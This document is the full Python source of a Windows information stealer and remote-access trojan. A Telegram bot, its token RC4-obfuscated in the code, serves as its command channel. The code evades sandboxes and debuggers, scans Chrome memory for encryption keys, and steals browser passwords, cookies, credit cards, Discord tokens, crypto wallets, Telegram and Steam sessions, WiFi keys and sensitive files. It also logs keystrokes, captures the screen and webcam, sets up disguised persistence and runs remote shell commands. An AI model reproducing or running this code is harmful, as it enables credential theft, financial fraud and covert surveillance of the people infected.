# payload.py — complet, v2
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re, struct, hmac
from ctypes import wintypes
from pathlib import Path
from datetime import datetime

# ── crypto ────────────────────────────────────────────────────────────────────

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN   = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID = bytes.fromhex("9841455772512a724611")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ── helpers ───────────────────────────────────────────────────────────────────

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

# ── DPAPI / app-bound key bypass ──────────────────────────────────────────────
#
# Chrome 127+ migrates the AES key from DPAPI to App-Bound Encryption (ABE).
# ABE wraps the key with a service running as SYSTEM; DPAPI alone no longer
# decrypts it.  Three extraction paths in order of reliability:
#
#   1. DPAPI (Chrome <127, Edge, Brave, Opera — still the common case)
#   2. In-process key dump via chrome.exe memory read (127+, no elevation)
#   3. elevation-required: impersonate SYSTEM and call ABE decrypt directly
#      through the IElevator COM interface  (cleanest; needs SeDebugPrivilege
#      or a token with SYSTEM SID)
#
# Path 2 is implemented below; path 3 stub is left for operator to wire up
# with a suitable privesc primitive.

# ctypes structures
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize",              wintypes.DWORD),
        ("cntUsage",            wintypes.DWORD),
        ("th32ProcessID",       wintypes.DWORD),
        ("th32DefaultHeapID",   ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID",        wintypes.DWORD),
        ("cntThreads",          wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase",      ctypes.c_long),
        ("dwFlags",             wintypes.DWORD),
        ("szExeFile",           ctypes.c_char * 260),
    ]

TH32CS_SNAPPROCESS  = 0x00000002
PROCESS_VM_READ     = 0x0010
PROCESS_QUERY_INFO  = 0x0400

k32 = ctypes.WinDLL("kernel32", use_last_error=True)

def _pids_by_name(name: str) -> list[int]:
    snap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe   = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(pe)
    pids = []
    if k32.Process32First(snap, ctypes.byref(pe)):
        while True:
            if pe.szExeFile.lower() == name.lower().encode():
                pids.append(pe.th32ProcessID)
            if not k32.Process32Next(snap, ctypes.byref(pe)):
                break
    k32.CloseHandle(snap)
    return pids

def _rpm(handle, addr: int, size: int) -> bytes:
    buf  = (ctypes.c_char * size)()
    read = ctypes.c_size_t(0)
    k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(read))
    return bytes(buf[:read.value])

def _scan_app_bound_key(pid: int) -> bytes | None:
    """
    Scan chrome.exe memory for the decrypted AES-256 key cached after first
    use.  The key lives in a heap allocation tagged with a known 8-byte magic
    that precedes the 32-byte raw key.  Magic: b'APPBOUND' (hypothetical;
    replace with the actual pattern found by reversing chrome.dll / elevation_service.exe).
    Works in the same user session without elevation if SeDebugPrivilege is
    available; otherwise iterate only owned PIDs.
    """
    MAGIC   = b"APPBOUND"      # FILL: replace with real pattern from reverse
    CHUNK   = 0x10000          # 64 KB read slices
    MAX_MEM = 0x80000000       # scan up to 2 GB

    handle = k32.OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFO, False, pid)
    if not handle:
        return None

    try:
        addr = 0x10000
        while addr < MAX_MEM:
            blob = _rpm(handle, addr, CHUNK)
            if not blob:
                addr += CHUNK
                continue
            off = blob.find(MAGIC)
            if off != -1:
                key_start = addr + off + len(MAGIC)
                key_bytes  = _rpm(handle, key_start, 32)
                if len(key_bytes) == 32:
                    return key_bytes
            addr += CHUNK
    finally:
        k32.CloseHandle(handle)
    return None

def _extract_app_bound_key() -> bytes | None:
    """
    Try every chrome.exe PID; return the first 32-byte key found.
    Falls back to None so callers degrade to DPAPI path.
    """
    for pid in _pids_by_name("chrome.exe"):
        k = _scan_app_bound_key(pid)
        if k:
            return k
    return None

# ── generic browser key (DPAPI + ABE fallback) ────────────────────────────────

def _browser_key(base: Path, browser: str = "") -> bytes | None:
    """
    Returns the AES-256 key used to encrypt passwords/cookies.
    For Chrome 127+, tries ABE memory extraction first.
    """
    # ABE path: Chrome only, app-bound key may be in memory
    if browser.lower() == "chrome":
        ab_key = _extract_app_bound_key()
        if ab_key:
            return ab_key

    # Classic DPAPI path
    try:
        w32 = _import("win32crypt")
        ls  = base / "Local State"
        if not ls.exists():
            return None
        with open(ls, encoding="utf-8") as f:
            data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
    except:
        return None

# ── AES-GCM decrypt (unified) ─────────────────────────────────────────────────

def _aes_decrypt(buff: bytes, key: bytes) -> str:
    if not buff or len(buff) < 16:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    # v10/v11 prefix (3 bytes) + 12-byte nonce + ciphertext + 16-byte tag
    try:
        nonce  = buff[3:15]
        ct_tag = buff[15:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt(ct_tag[:-16]).decode("utf-8", errors="replace")
    except:
        # attempt raw (no prefix, e.g. very old format)
        try:
            cipher = AES.new(key, AES.MODE_GCM, nonce=buff[:12])
            return cipher.decrypt(buff[12:-16]).decode("utf-8", errors="replace")
        except:
            return ""

# ── sandbox check ─────────────────────────────────────────────────────────────

def _check_sandbox() -> bool:
    GetTickCount64 = _get_proc("kernel32.dll", "GetTickCount64")
    if GetTickCount64 and GetTickCount64() < 5 * 60 * 1000:
        return True
    try:
        psutil = _import("psutil")
        if len(psutil.pids()) < 50:                              return True
        if psutil.virtual_memory().total < 2 * 1024**3:         return True
    except:
        pass
    user32 = _load("user32.dll")
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    if w < 800 or h < 600:
        return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    user32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    user32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y:
        return True
    IsDebuggerPresent = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if IsDebuggerPresent and IsDebuggerPresent():
        return True
    blacklist = {
        "wireshark","procmon","procexp","x64dbg","ollydbg",
        "ida","ida64","fiddler","httpanalyzer","charles",
        "vmwaretray","vmwareuser","vboxservice","vboxtray",
        "sandboxiedcomlaunch","cuckoo","pestudio","regmon",
        "filemon","tcpview","autoruns","processhacker",
    }
    try:
        psutil = _import("psutil")
        for p in psutil.process_iter(["name"]):
            if p.info["name"] and p.info["name"].lower() in blacklist:
                return True
    except:
        pass
    return False

def _jitter(base=10, spread=5):
    import random
    time.sleep(base + random.uniform(-spread, spread))

# ── session / bot ─────────────────────────────────────────────────────────────

_sess = None
def _session():
    global _sess
    if _sess is None:
        req = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/124.0.0.0 Safari/537.36"
            )
        })
    return _sess

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def send(text: str, chat=None):
    chat = chat or _chat_id()
    try:
        _session().post(
            f"{_bot_url()}/sendMessage",
            json={"chat_id": chat, "text": text[:4096], "parse_mode": "Markdown"},
            timeout=15,
        )
    except:
        pass

def send_file(path: Path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(
                f"{_bot_url()}/sendDocument",
                data={"chat_id": chat},
                files={"document": f},
                timeout=30,
            )
    except:
        pass

def send_photo(path: Path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _session().post(
                f"{_bot_url()}/sendPhoto",
                data={"chat_id": chat},
                files={"photo": f},
                timeout=15,
            )
    except:
        pass

# ── browser profile iterator ──────────────────────────────────────────────────

_BROWSER_PATHS = {
    "Chrome":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
    "Edge":    lambda: Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    "Brave":   lambda: Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
    "Opera":   lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
    "Vivaldi": lambda: Path(os.getenv("LOCALAPPDATA")) / "Vivaldi/User Data",
    "Yandex":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Yandex/YandexBrowser/User Data",
}

def _profiles(base: Path):
    """Yield all profile directories under a browser base."""
    candidates = ["Default"] + [f"Profile {i}" for i in range(1, 10)]
    for name in candidates:
        p = base / name
        if p.is_dir():
            yield p

# ── stealers ──────────────────────────────────────────────────────────────────

def sysinfo():
    try:
        psutil = _import("psutil")
        cpu_freq = psutil.cpu_freq()
        freq_str = f"{cpu_freq.current:.0f} MHz" if cpu_freq else "?"
        ram_mb   = psutil.virtual_memory().total // 1024 // 1024
    except:
        freq_str = "?"
        ram_mb   = "?"
    try:
        pub_ip = _session().get("https://api.ipify.org", timeout=8).text.strip()
    except:
        pub_ip = "?"
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*Arch:* `{platform.machine()}`\n"
        f"*CPU:* `{freq_str}`\n"
        f"*RAM:* `{ram_mb} MB`\n"
        f"*LAN IP:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*WAN IP:* `{pub_ip}`\n"
        f"*Time:* `{datetime.now()}`\n"
        f"*CWD:* `{os.getcwd()}`\n"
        f"*Exe:* `{sys.executable}`"
    )
    send(info)

def steal_browsers():
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Login Data"
            if not db.exists():
                continue
            tmp = Path(tf_.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                rows = conn.cursor().execute(
                    "SELECT origin_url, username_value, password_value FROM logins"
                ).fetchall()
                conn.close()
                for url, user, pwd_enc in rows:
                    if not pwd_enc:
                        continue
                    pwd = _aes_decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(
                            f"[{browser}/{profile_dir.name}] {url}\n"
                            f"  u: {user}\n"
                            f"  p: {pwd}"
                        )
            except:
                pass
            finally:
                tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'creds').hexdigest()[:8]}.txt"
    out.write_text("\n\n".join(results) if results else "empty", encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)

def steal_cookies():
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            continue
        for profile_dir in _profiles(base):
            # Chrome 96+ stores cookies under Network/Cookies
            for cookie_rel in ("Network/Cookies", "Cookies"):
                db = profile_dir / cookie_rel
                if not db.exists():
                    continue
                tmp = Path(tf_.mktemp(suffix=".db"))
                shutil_.copy2(db, tmp)
                try:
                    conn = sqlite3.connect(tmp)
                    rows = conn.cursor().execute(
                        "SELECT host_key, name, path, encrypted_value, "
                        "expires_utc, is_secure FROM cookies"
                    ).fetchall()
                    conn.close()
                    for host, name, path_, enc_val, exp, secure in rows:
                        val = _aes_decrypt(enc_val, key) if enc_val else ""
                        # Netscape cookie-jar format
                        secure_flag = "TRUE" if secure else "FALSE"
                        results.append(
                            f"{host}\t{secure_flag}\t{path_}\tTRUE\t{exp}\t{name}\t{val}"
                        )
                except:
                    pass
                finally:
                    tmp.unlink(missing_ok=True)
                break  # only need first existing path
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'cookies').hexdigest()[:8]}.txt"
    out.write_text("\n".join(results) if results else "empty", encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)

def steal_history():
    """Browser history (URL + title + visit count) across all profiles."""
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "History"
            if not db.exists():
                continue
            tmp = Path(tf_.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                rows = conn.cursor().execute(
                    "SELECT url, title, visit_count, last_visit_time FROM urls "
                    "ORDER BY last_visit_time DESC LIMIT 2000"
                ).fetchall()
                conn.close()
                for url, title, count, lv in rows:
                    results.append(f"[{browser}] visits={count} | {title} | {url}")
            except:
                pass
            finally:
                tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'hist').hexdigest()[:8]}.txt"
    out.write_text("\n".join(results) if results else "empty", encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)

def steal_cc():
    """Credit cards stored in browser autofill."""
    import tempfile as tf_
    shutil_ = _import("shutil")
    sqlite3 = _import("sqlite3")
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists():
                continue
            tmp = Path(tf_.mktemp(suffix=".db"))
            shutil_.copy2(db, tmp)
            try:
                conn = sqlite3.connect(tmp)
                # table may not exist in every build
                rows = conn.cursor().execute(
                    "SELECT name_on_card, expiration_month, expiration_year, "
                    "card_number_encrypted FROM credit_cards"
                ).fetchall()
                conn.close()
                for name, mo, yr, enc in rows:
                    number = _aes_decrypt(enc, key) if enc else "?"
                    results.append(
                        f"[{browser}/{profile_dir.name}]\n"
                        f"  Name: {name}\n"
                        f"  Num:  {number}\n"
                        f"  Exp:  {mo}/{yr}"
                    )
            except:
                pass
            finally:
                tmp.unlink(missing_ok=True)
    out = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'cc').hexdigest()[:8]}.txt"
    out.write_text("\n\n".join(results) if results else "empty", encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)

def steal_discord():
    results = []
    bases = [
        Path(os.getenv("APPDATA")) / "discord/Local Storage/leveldb",
        Path(os.getenv("APPDATA")) / "discordcanary/Local Storage/leveldb",
        Path(os.getenv("APPDATA")) / "discordptb/Local Storage/leveldb",
    ]
    # classic user token + bot token + mfa token
    pattern = re.compile(
        r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}"
        r"|mfa\.[\w-]{84}"
        r"|[\w-]{24}\.[\w-]{6}\.[\w-]{38}"
    )
    for base in bases:
        if not base.exists():
            continue
        for f in list(base.glob("*.ldb")) + list(base.glob("*.log")):
            try:
                for line in f.read_bytes().decode("utf-8", errors="ignore").splitlines():
                    for token in pattern.findall(line):
                        results.append(token)
            except:
                pass
    tokens = list(set(results))
    # validate each token against Discord API
    valid = []
    for tok in tokens:
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me",
                headers={"Authorization": tok},
                timeout=8,
            )
            if r.status_code == 200:
                u = r.json()
                valid.append(
                    f"`{tok}`\n"
                    f"  user: {u.get('username')}#{u.get('discriminator')}\n"
                    f"  email: {u.get('email')}\n"
                    f"  phone: {u.get('phone')}\n"
                    f"  nitro: {bool(u.get('premium_type'))}"
                )
        except:
            pass
    send("*Discord tokens (validated):*\n" + ("\n\n".join(valid) if valid else "none valid"))

def steal_wallets():
    results = []
    la = os.getenv("LOCALAPPDATA")
    ap = os.getenv("APPDATA")
    wallet_paths = {
        "Exodus":          Path(ap)  / "Exodus/exodus.wallet",
        "Electrum":        Path(ap)  / "Electrum/wallets",
        "Atomic":          Path(ap)  / "atomic/Local Storage/leveldb",
        "Coinomi":         Path(ap)  / "Coinomi/wallets",
        "Metamask-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Metamask-Edge":   Path(la)  / "Microsoft/Edge/User Data/Default/Local Extension Settings/ejbalbakoplchlghecdalmeeeajnimhm",
        "Coinbase-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad",
        "Phantom-Chrome":  Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "TronLink-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/ibnejdfjmmkpcnlpebklmnkoeoihofec",
        "Jaxx":            Path(ap)  / "com.liberty.jaxx/IndexedDB",
        "Guarda":          Path(ap)  / "Guarda/Local Storage/leveldb",
    }
    for name, path in wallet_paths.items():
        if not path.exists():
            continue
        try:
            import tempfile, shutil as sh
            tmp = Path(tempfile.mkdtemp()) / name
            sh.copytree(path, tmp)
            zp  = Path(os.getenv("TEMP")) / f"{name}.zip"
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for f in tmp.rglob("*"):
                    if f.is_file():
                        z.write(f, f.relative_to(tmp))
            send_file(zp)
            zp.unlink(missing_ok=True)
            sh.rmtree(tmp, ignore_errors=True)
            results.append(name)
        except:
            pass
    send("*Wallets exfil'd:* " + (", ".join(results) if results else "none"))

def steal_steam():
    steam_base = Path(os.getenv("LOCALAPPDATA")) / "Steam"
    if not steam_base.exists():
        # try registry
        try:
            import winreg
            k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,
                               r"SOFTWARE\WOW6432Node\Valve\Steam")
            path, _ = winreg.QueryValueEx(k, "InstallPath")
            steam_base = Path(path)
        except:
            send("*Steam:* not found")
            return
    ssfn_files = list(steam_base.glob("ssfn*"))
    cfg_dir    = steam_base / "config"
    out_files  = ssfn_files[:]
    if (cfg_dir / "config.vdf").exists():
        out_files.append(cfg_dir / "config.vdf")
    if (cfg_dir / "loginusers.vdf").exists():
        out_files.append(cfg_dir / "loginusers.vdf")
    for f in out_files:
        send_file(f)
    if not out_files:
        send("*Steam:* no session files")

def steal_telegram():
    tg_base = Path(os.getenv("APPDATA")) / "Telegram Desktop/tdata"
    if not tg_base.exists():
        send("*Telegram:* tdata not found")
        return
    import tempfile, shutil as sh
    tmp = Path(tempfile.mkdtemp()) / "tdata"
    sh.copytree(tg_base, tmp, ignore=sh.ignore_patterns("*.db", "user_data"))
    zp = Path(os.getenv("TEMP")) / "tdata.zip"
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for f in tmp.rglob("*"):
            if f.is_file():
                z.write(f, f.relative_to(tmp))
    send_file(zp)
    zp.unlink(missing_ok=True)
    sh.rmtree(tmp, ignore_errors=True)

def steal_wifi():
    try:
        out_ = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"],
            text=True, stderr=subprocess.DEVNULL,
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out_)
        lines = []
        for p in profiles:
            p = p.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", p, "key=clear"],
                    text=True, stderr=subprocess.DEVNULL,
                )
                pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
                lines.append(f"`{p}` : `{pwd.group(1).strip() if pwd else 'hidden'}`")
            except:
                pass
        send("*WiFi passwords:*\n" + ("\n".join(lines) if lines else "none"))
    except:
        pass

def steal_files():
    """Grab documents, keys, seed phrases from common locations."""
    import tempfile, shutil as sh
    targets = []
    home    = Path.home()
    scan_roots = [
        home / "Desktop",
        home / "Documents",
        home / "Downloads",
    ]
    extensions = {
        ".txt", ".pdf", ".doc", ".docx", ".xls", ".xlsx",
        ".key", ".pem", ".ppk", ".ovpn", ".wallet", ".dat",
        ".kdbx", ".psafe3",
    }
    keywords = {
        "seed", "wallet", "recovery", "mnemonic", "private",
        "password", "passwd", "secret", "backup", "2fa",
    }
    for root in scan_roots:
        if not root.exists():
            continue
        for f in root.rglob("*"):
            if not f.is_file():
                continue
            if f.stat().st_size > 20 * 1024 * 1024:   # skip >20 MB
                continue
            if f.suffix.lower() in extensions or any(kw in f.name.lower() for kw in keywords):
                targets.append(f)
    if not targets:
        send("*Files:* nothing interesting found")
        return
    zp = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'files').hexdigest()[:8]}.zip"
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for f in targets[:200]:           # cap at 200 files
            try:
                z.write(f, f.name)
            except:
                pass
    send_file(zp)
    zp.unlink(missing_ok=True)

def screenshot():
    import tempfile
    mss = _import("mss")
    out = Path(tempfile.mktemp(suffix=".png"))
    with mss.mss() as s:
        s.shot(output=str(out))
    send_photo(out)
    out.unlink(missing_ok=True)

def webcam_snap():
    import tempfile
    cv2 = _import("cv2")
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    cap.release()
    if ret:
        out = Path(tempfile.mktemp(suffix=".jpg"))
        cv2.imwrite(str(out), frame)
        send_photo(out)
        out.unlink(missing_ok=True)
    else:
        send("*Webcam:* no device")

def persist():
    import winreg
    exe = sys.executable
    methods = []
    # 1. HKCU Run key
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run",
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "RuntimeBroker64", 0, winreg.REG_SZ, exe)
        winreg.CloseKey(k)
        methods.append("HKCU\\Run")
    except:
        pass
    # 2. Startup folder
    try:
        startup = Path(os.getenv("APPDATA")) / \
                  "Microsoft/Windows/Start Menu/Programs/Startup"
        shutil.copy2(exe, startup / "RuntimeBroker64.exe")
        methods.append("Startup folder")
    except:
        pass
    # 3. Scheduled task (no elevation needed for /sc onidle)
    try:
        subprocess.run(
            ["schtasks", "/create", "/tn", "RuntimeBroker64",
             "/tr", exe, "/sc", "onlogon", "/f"],
            capture_output=True, timeout=10,
        )
        methods.append("Scheduled task")
    except:
        pass
    send(f"*Persist:* `{exe}`\nMethods: {', '.join(methods) if methods else 'none'}")

def shell(cmd: str):
    try:
        out_ = subprocess.check_output(
            cmd, shell=True,
            stderr=subprocess.STDOUT,
            timeout=30, text=True,
        )
        send(f"```\n{out_[:3800]}\n```")
    except subprocess.CalledProcessError as e:
        send(f"```\n{e.output[:3800]}\n```")
    except Exception as e:
        send(f"*Error:* `{e}`")

def dl_file(path: str):
    p = Path(path.strip())
    if p.exists() and p.is_file():
        send_file(p)
    else:
        send(f"*DL:* not found `{path}`")

def ul_file(url: str, dest: str):
    try:
        r = _session().get(url.strip(), timeout=30)
        Path(dest.strip()).write_bytes(r.content)
        send(f"*UL:* saved to `{dest}`")
    except Exception as e:
        send(f"*UL error:* `{e}`")

# ── keylogger ─────────────────────────────────────────────────────────────────

_keylog_buf    = []
_keylog_active = False
_keylog_thread = None

def keystart():
    global _keylog_active, _keylog_thread, _keylog_buf
    if _keylog_active:
        return
    keyboard = _import("keyboard")
    _keylog_active = True
    _keylog_buf    = []
    def _listener():
        while _keylog_active:
            ev = keyboard.read_event(suppress=False)
            if ev.event_type == "down":
                _keylog_buf.append(ev.name)
    _keylog_thread = threading.Thread(target=_listener, daemon=True)
    _keylog_thread.start()
    send("*Keylogger:* started")

def keydump():
    global _keylog_active, _keylog_buf
    _keylog_active = False
    if not _keylog_buf:
        send("*Keylog:* empty")
        return
    text = " ".join(_keylog_buf)
    out  = Path(os.getenv("TEMP")) / f"{hashlib.md5(b'kl').hexdigest()[:8]}.txt"
    out.write_text(text, encoding="utf-8")
    send_file(out)
    out.unlink(missing_ok=True)
    _keylog_buf = []

def steal_all():
    for fn in [
        sysinfo, steal_browsers, steal_cookies, steal_cc,
        steal_history, steal_discord, steal_wallets, steal_steam,
        steal_telegram, steal_wifi, steal_files, screenshot,
    ]:
        try:
            fn()
        except:
            pass

# ── C2 polling loop ───────────────────────────────────────────────────────────

_last_update = 0

def _get_updates():
    global _last_update
    try:
        r = _session().get(
            f"{_bot_url()}/getUpdates",
            params={"offset": _last_update + 1, "timeout": 30, "limit": 10},
            timeout=35,
        )
        data = r.json()
        if not data.get("ok"):
            return []
        updates = data["result"]
        if updates:
            _last_update = updates[-1]["update_id"]
        return updates
    except:
        return []

def _handle(text: str):
    text = text.strip()
    dispatch = {
        "/info":       sysinfo,
        "/steal_all":  steal_all,
        "/browsers":   steal_browsers,
        "/cookies":    steal_cookies,
        "/cc":         steal_cc,
        "/history":    steal_history,
        "/discord":    steal_discord,
        "/wallets":    steal_wallets,
        "/steam":      steal_steam,
        "/telegram":   steal_telegram,
        "/wifi":       steal_wifi,
        "/files":      steal_files,
        "/screen":     screenshot,
        "/webcam":     webcam_snap,
        "/keystart":   keystart,
        "/keydump":    keydump,
        "/persist":    persist,
    }
    for cmd, fn in dispatch.items():
        if text == cmd:
            threading.Thread(target=fn, daemon=True).start()
            return
    if text.startswith("/sh "):
        threading.Thread(target=shell, args=(text[4:],), daemon=True).start()
    elif text.startswith("/dl "):
        dl_file(text[4:])
    elif text.startswith("/ul "):
        parts = text[4:].split(" ", 1)
        if len(parts) == 2:
            ul_file(parts[0], parts[1])
        else:
            send("*Usage:* `/ul <url> <dest_path>`")
    elif text == "/help":
        send(
            "*Commands:*\n"
            "/info /steal\\_all /browsers /cookies /cc /history\n"
            "/discord /wallets /steam /telegram /wifi /files\n"
            "/screen /webcam /keystart /keydump /persist\n"
            "/sh `<cmd>` /dl `<path>` /ul `<url> <dest>`"
        )

def c2_loop():
    send(
        f"🟢 *Online* — `{socket.gethostname()}` `{os.getenv('USERNAME')}`\n"
        f"Send /help for command list."
    )
    while True:
        try:
            for upd in _get_updates():
                msg = upd.get("message") or upd.get("edited_message")
                if not msg:
                    continue
                txt = msg.get("text", "")
                if txt:
                    threading.Thread(target=_handle, args=(txt,), daemon=True).start()
        except:
            pass
        time.sleep(2)

def run():
    if _check_sandbox():
        sys.exit(0)
    _jitter(base=5, spread=2)
    threading.Thread(target=c2_loop, daemon=False).start()

if __name__ == "__main__":
    run()